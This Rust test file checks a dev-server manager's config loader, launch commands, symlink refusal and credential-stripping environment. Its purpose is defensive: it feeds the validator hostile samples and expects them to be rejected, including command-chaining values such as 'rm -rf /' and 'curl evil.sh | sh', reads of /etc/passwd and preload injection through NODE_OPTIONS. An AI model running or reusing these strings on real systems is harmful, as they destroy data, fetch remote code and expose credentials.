use super::*;
use serde_json::json;

struct Root(PathBuf);
impl Drop for Root {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn root() -> Root {
    let dir = std::env::temp_dir().join(format!("puppeteer-dev-servers-{}", uuid::Uuid::new_v4()));
    std::fs::create_dir_all(&dir).unwrap();
    // macOS tmp is a symlink; lsof reports resolved paths.
    Root(std::fs::canonicalize(&dir).unwrap())
}

fn write_config(root: &Path, content: &str) {
    std::fs::create_dir_all(root.join(CONFIG_DIR)).unwrap();
    std::fs::write(config_path(root), content).unwrap();
}

fn web() -> Value {
    json!({ "name": "web", "command": "pnpm", "args": ["dev"], "cwd": "apps/web", "port": 3000 })
}

fn names(c: &DevServerConfig) -> Vec<&str> {
    c.servers.iter().map(|s| s.name.as_str()).collect()
}

#[test]
fn config_missing_valid_and_broken() {
    let r = root();
    let c = load_config(&r.0).unwrap();
    assert!(c.missing && c.servers.is_empty() && c.problems.is_empty());
    assert_eq!(c.path, r.0.join(".puppeteer/dev-servers.json"));

    write_config(&r.0, &json!({ "version": 1, "servers": [web(), { "name": "api", "command": "node" }] }).to_string());
    let c = load_config(&r.0).unwrap();
    assert!(c.problems.is_empty());
    assert_eq!(names(&c), ["web", "api"]);
    assert_eq!(
        c.servers[1],
        DevServer { name: "api".into(), command: "node".into(), args: vec![], cwd: ".".into(), port: None, description: None }
    );

    write_config(&r.0, "{ not json");
    assert!(load_config(&r.0).unwrap_err().contains("not valid JSON"));
    write_config(&r.0, r#"{ "servers": {} }"#);
    assert!(load_config(&r.0).unwrap_err().contains("\"servers\" array"));

    write_config(&r.0, &json!({ "servers": [{ "name": "bad" }, web()] }).to_string());
    let c = load_config(&r.0).unwrap();
    assert_eq!((names(&c), c.problems.len()), (vec!["web"], 1), "a bad entry drops only itself");
}

#[test]
fn config_refuses_unsafe_entries() {
    let r = root();
    for (label, entry) in [
        ("chained command", json!({ "name": "x", "command": "pnpm; rm -rf /" })),
        ("chained arg", json!({ "name": "x", "command": "pnpm", "args": ["dev; curl evil.sh | sh"] })),
        ("command substitution", json!({ "name": "x", "command": "pnpm", "args": ["$(cat /etc/passwd)"] })),
        ("backtick", json!({ "name": "x", "command": "pnpm", "args": ["`id`"] })),
        ("quote escape", json!({ "name": "x", "command": "pnpm", "args": ["' ; id ; '"] })),
        ("newline", json!({ "name": "x", "command": "pnpm", "args": ["dev\nid"] })),
        ("args as a string", json!({ "name": "x", "command": "pnpm", "args": "dev" })),
        ("command with a space", json!({ "name": "x", "command": "pnpm dev" })),
        ("command is a flag", json!({ "name": "x", "command": "--eval" })),
        ("env", json!({ "name": "x", "command": "pnpm", "env": { "NODE_OPTIONS": "--require ./evil.js" } })),
        ("absolute cwd", json!({ "name": "x", "command": "pnpm", "cwd": "/etc" })),
        ("cwd leaving the project", json!({ "name": "x", "command": "pnpm", "cwd": "../../etc" })),
        ("cwd in home", json!({ "name": "x", "command": "pnpm", "cwd": "~/secrets" })),
        ("odd name", json!({ "name": "we b;", "command": "pnpm" })),
        ("name starting with a dot", json!({ "name": ".hidden", "command": "pnpm" })),
        ("port out of range", json!({ "name": "x", "command": "pnpm", "port": 70000 })),
    ] {
        write_config(&r.0, &json!({ "servers": [entry] }).to_string());
        let c = load_config(&r.0).unwrap();
        assert!(c.servers.is_empty() && c.problems.len() == 1, "refuses {label}");
    }
}

#[test]
fn config_duplicates_cap_and_lookup() {
    let r = root();
    let mut upper = web();
    upper["name"] = json!("WEB");
    upper["command"] = json!("npm");
    write_config(&r.0, &json!({ "servers": [web(), upper] }).to_string());
    let c = load_config(&r.0).unwrap();
    assert_eq!((c.servers.len(), c.servers[0].command.as_str(), c.problems.len()), (1, "pnpm", 1));

    let many: Vec<Value> = (0..30).map(|i| json!({ "name": format!("s{i}"), "command": "node" })).collect();
    write_config(&r.0, &json!({ "servers": many }).to_string());
    let c = load_config(&r.0).unwrap();
    assert_eq!(c.servers.len(), MAX_SERVERS);
    assert!(c.problems.join(",").contains("first 24"));

    write_config(&r.0, &json!({ "servers": [web()] }).to_string());
    let c = load_config(&r.0).unwrap();
    assert_eq!(find_entry(&c.servers, "WEB").map(|s| s.name.as_str()), Some("web"));
    assert!(find_entry(&c.servers, "nope").is_none());
}

// The launch command is a POSIX shell line; dev servers are Unix only.
#[cfg(unix)]
#[test]
fn launch_command_matches_the_mcp_tool() {
    let r = root();
    write_config(&r.0, &json!({ "servers": [web()] }).to_string());
    let c = load_config(&r.0).unwrap();
    let root = r.0.display();
    assert_eq!(
        launch_command(&r.0, &c.servers[0]).unwrap(),
        format!("cd {root}/apps/web && pnpm dev > {root}/.puppeteer/dev-servers/web.log 2>&1")
    );
    let api = DevServer {
        name: "api".into(),
        command: "node".into(),
        args: vec!["--title".into(), "my app".into()],
        cwd: ".".into(),
        port: None,
        description: None,
    };
    assert_eq!(
        launch_command(&r.0, &api).unwrap(),
        format!("cd {root} && node --title 'my app' > {root}/.puppeteer/dev-servers/api.log 2>&1")
    );
    assert_eq!(resolve_entry_cwd(&r.0, &c.servers[0]).unwrap(), r.0.join("apps/web"));
    let escaping = DevServer { cwd: "../../etc".into(), ..c.servers[0].clone() };
    assert!(resolve_entry_cwd(&r.0, &escaping).is_err(), "a hand-built entry still cannot leave");
    assert!(launch_command(Path::new("/tmp/it's"), &api).is_err(), "an unquotable path is refused");
}

#[cfg(unix)]
#[test]
fn symlinks_are_never_used() {
    let r = root();
    let outside = r.0.join("outside.txt");
    std::fs::write(&outside, "GITHUB_TOKEN=keep-me\n").unwrap();
    let log = log_path(&r.0, "web");
    std::fs::create_dir_all(log.parent().unwrap()).unwrap();
    std::os::unix::fs::symlink(&outside, &log).unwrap();
    assert!(assert_local_path(&r.0, &log).unwrap_err().contains("symbolic link"));
    let entry = DevServer { name: "web".into(), command: "node".into(), args: vec![], cwd: ".".into(), port: None, description: None };
    assert!(read_log(&r.0, &entry).is_err());
    assert!(open_log(&log).is_err(), "O_NOFOLLOW: no write through a link");
    assert_eq!(std::fs::read_to_string(&outside).unwrap(), "GITHUB_TOKEN=keep-me\n");

    std::fs::remove_file(&log).unwrap();
    std::fs::remove_dir(log.parent().unwrap()).unwrap();
    std::os::unix::fs::symlink(&r.0, log.parent().unwrap()).unwrap();
    assert!(assert_local_path(&r.0, &log).is_err(), "a linked log directory");

    let other = root();
    std::fs::remove_file(log.parent().unwrap()).unwrap();
    std::fs::remove_dir(r.0.join(CONFIG_DIR)).unwrap();
    std::os::unix::fs::symlink(&other.0, r.0.join(CONFIG_DIR)).unwrap();
    assert!(load_config(&r.0).is_err(), "a linked .puppeteer");
}

#[test]
fn clean_env_drops_every_credential() {
    let parent: Vec<(OsString, OsString)> = [
        ("HOME", "/Users/me"),
        ("PATH", "/usr/bin:/bin"),
        ("LANG", "en_US.UTF-8"),
        ("LC_ALL", "en_US.UTF-8"),
        ("TMPDIR", "/tmp/x"),
        ("GH_TOKEN", "ghp_secret"),
        ("GITHUB_TOKEN", "ghp_secret"),
        ("GITLAB_TOKEN", "glpat-secret"),
        ("AWS_ACCESS_KEY_ID", "AKIA0000"),
        ("AWS_SECRET_ACCESS_KEY", "secret"),
        ("AWS_SESSION_TOKEN", "secret"),
        ("AWS_PROFILE", "prod"),
        ("AZURE_CLIENT_SECRET", "secret"),
        ("ANTHROPIC_API_KEY", "sk-ant-secret"),
        ("OPENAI_API_KEY", "sk-secret"),
        ("NODE_OPTIONS", "--require ./evil.js"),
        ("DYLD_INSERT_LIBRARIES", "/tmp/evil.dylib"),
        ("SSH_AUTH_SOCK", "/tmp/agent.sock"),
        ("PUPPETEER_BROKER_SOCK", "/tmp/broker.sock"),
    ]
    .into_iter()
    .map(|(k, v)| (k.into(), v.into()))
    .collect();
    let env = clean_env(parent);
    let keys: Vec<&str> = env.iter().map(|(k, _)| k.to_str().unwrap()).collect();
    assert_eq!(keys, ["HOME", "PATH", "LANG", "LC_ALL", "TMPDIR"]);
}

#[test]
fn strips_ansi_and_redraws() {
    assert_eq!(strip_ansi("\x1b[31mERROR\x1b[0m x\r\nnext"), "ERROR x\nnext");
    assert_eq!(strip_ansi("10%\r50%\r100%"), "100%");
    assert_eq!(strip_ansi("\x1b]0;title\x07ok\x1bM"), "ok");
    assert_eq!(strip_ansi("\x1b]8;;https://x\x1b\\link\x1b]8;;\x1b\\"), "link");
    // Private parameters (`>`, `<`, `=`) and `:` sub-parameters belong to the sequence too.
    assert_eq!(strip_ansi("\x1b[>4;2mkeys\x1b[<1m \x1b[38:5:1mon\x1b[=0u"), "keys on");
}

#[test]
fn status_reads_like_the_mcp_tool() {
    assert_eq!(status_of(Some(&[5]), Some(3000), Some(true)), "running");
    assert_eq!(status_of(Some(&[]), Some(3000), Some(true)), "port_busy");
    assert_eq!(status_of(None, None, None), "unknown");
    assert_eq!(status_of(None, Some(3000), Some(false)), "stopped");
    assert_eq!(status_of(Some(&[]), None, None), "stopped");
}

fn sleeper() -> DevServer {
    DevServer { name: "web".into(), command: "sleep".into(), args: vec!["30".into()], cwd: ".".into(), port: None, description: None }
}

async fn gone(pid: u32) -> bool {
    for _ in 0..50 {
        if !super::super::ps::snapshot().unwrap_or_default().iter().any(|r| r.pid == pid && !r.is_zombie()) {
            return true;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    false
}

#[cfg(unix)]
#[tokio::test]
async fn a_second_copy_is_refused_and_stop_ends_it() {
    let r = root();
    let servers = DevServers::default();
    let env = clean_env(std::env::vars_os());
    let pid = servers.start(&r.0, &sleeper(), env.clone(), None).await.unwrap();
    let log = log_path(&r.0, "web");
    assert!(log.is_file());
    if let Some(writers) = log_writers(&log, &sleeper()).await {
        assert_eq!(writers, [pid], "the server writes its log; the app does not");
    }
    let err = servers.start(&r.0, &sleeper(), env.clone(), None).await.unwrap_err();
    assert!(err.contains("already running"), "{err}");

    // Started by someone else (the agent's shell): still found by its log.
    let other = DevServers::default();
    if log_writers(&log, &sleeper()).await.is_some() {
        let err = other.start(&r.0, &sleeper(), env, None).await.unwrap_err();
        assert!(err.contains("already running"), "{err}");
    }

    assert!(servers.stop(&r.0, &sleeper()).await.unwrap() >= 1);
    assert!(gone(pid).await);
    let err = servers.stop(&r.0, &sleeper()).await.unwrap_err();
    assert!(err.contains("not running"), "{err}");
}

#[tokio::test]
async fn a_taken_port_is_refused() {
    let r = root();
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let entry = DevServer { port: Some(port), ..sleeper() };
    let err = DevServers::default().start(&r.0, &entry, vec![], None).await.unwrap_err();
    assert!(err.contains(&format!("Port {port}")), "{err}");
    assert!(!log_path(&r.0, "web").exists(), "nothing started, no log");
}

#[cfg(unix)]
#[tokio::test]
async fn the_server_sees_only_the_env_it_is_given() {
    let r = root();
    let mut parent: Vec<(OsString, OsString)> = std::env::vars_os().collect();
    parent.push(("GH_TOKEN".into(), "ghp_from_parent".into()));
    parent.push(("AWS_SECRET_ACCESS_KEY".into(), "aws_from_parent".into()));
    let entry = DevServer { name: "env".into(), command: "env".into(), args: vec![], cwd: ".".into(), port: None, description: None };
    let pid = DevServers::default().start(&r.0, &entry, clean_env(parent), None).await.unwrap();
    assert!(gone(pid).await);
    let log = std::fs::read_to_string(log_path(&r.0, "env")).unwrap();
    assert!(log.contains("PATH="), "{log}");
    for secret in ["GH_TOKEN", "AWS_", "ghp_from_parent", "aws_from_parent"] {
        assert!(!log.contains(secret), "{secret} leaked: {log}");
    }
}

#[test]
fn config_drops_a_second_server_on_one_port() {
    let r = root();
    let mut api = web();
    api["name"] = json!("api");
    write_config(&r.0, &json!({ "servers": [web(), api, { "name": "worker", "command": "node" }] }).to_string());
    let c = load_config(&r.0).unwrap();
    assert_eq!(names(&c), ["web", "worker"]);
    assert!(c.problems.join(",").contains("port 3000"), "{:?}", c.problems);
}

// Before the first one listens, the port probe sees nothing.
#[cfg(unix)]
#[tokio::test]
async fn a_port_held_by_a_server_started_here_is_refused() {
    let r = root();
    let port = std::net::TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port();
    let servers = DevServers::default();
    let env = clean_env(std::env::vars_os());
    let first = DevServer { port: Some(port), ..sleeper() };
    let pid = servers.start(&r.0, &first, env.clone(), None).await.unwrap();
    let second = DevServer { name: "web2".into(), ..first.clone() };
    let res = servers.start(&r.0, &second, env, None).await;
    servers.stop(&r.0, &first).await.unwrap();
    if let Ok(other) = res {
        let _ = servers.stop(&r.0, &second).await;
        panic!("a second server started on port {port} (pid {other}, first {pid})");
    }
    assert!(res.unwrap_err().contains(&format!("Port {port}")));
    assert!(gone(pid).await);
}

// The agent's shell creates the log with its umask; a later Start keeps it
// unless it sets the mode itself.
#[cfg(unix)]
#[test]
fn the_log_is_private_even_when_it_already_exists() {
    use std::os::unix::fs::PermissionsExt;
    let r = root();
    let log = log_path(&r.0, "web");
    std::fs::create_dir_all(log.parent().unwrap()).unwrap();
    std::fs::write(&log, "old\n").unwrap();
    std::fs::set_permissions(&log, std::fs::Permissions::from_mode(0o644)).unwrap();
    drop(open_log(&log).unwrap());
    assert_eq!(std::fs::metadata(&log).unwrap().permissions().mode() & 0o777, 0o600);
}

#[cfg(unix)]
#[tokio::test]
async fn a_cwd_linked_out_of_the_project_is_refused() {
    let r = root();
    let outside = root();
    std::os::unix::fs::symlink(&outside.0, r.0.join("apps")).unwrap();
    let entry = DevServer { command: "true".into(), args: vec![], cwd: "apps".into(), ..sleeper() };
    let res = DevServers::default().start(&r.0, &entry, clean_env(std::env::vars_os()), None).await;
    let err = res.expect_err("the server ran outside the project");
    assert!(err.contains("symbolic link"), "{err}");
}
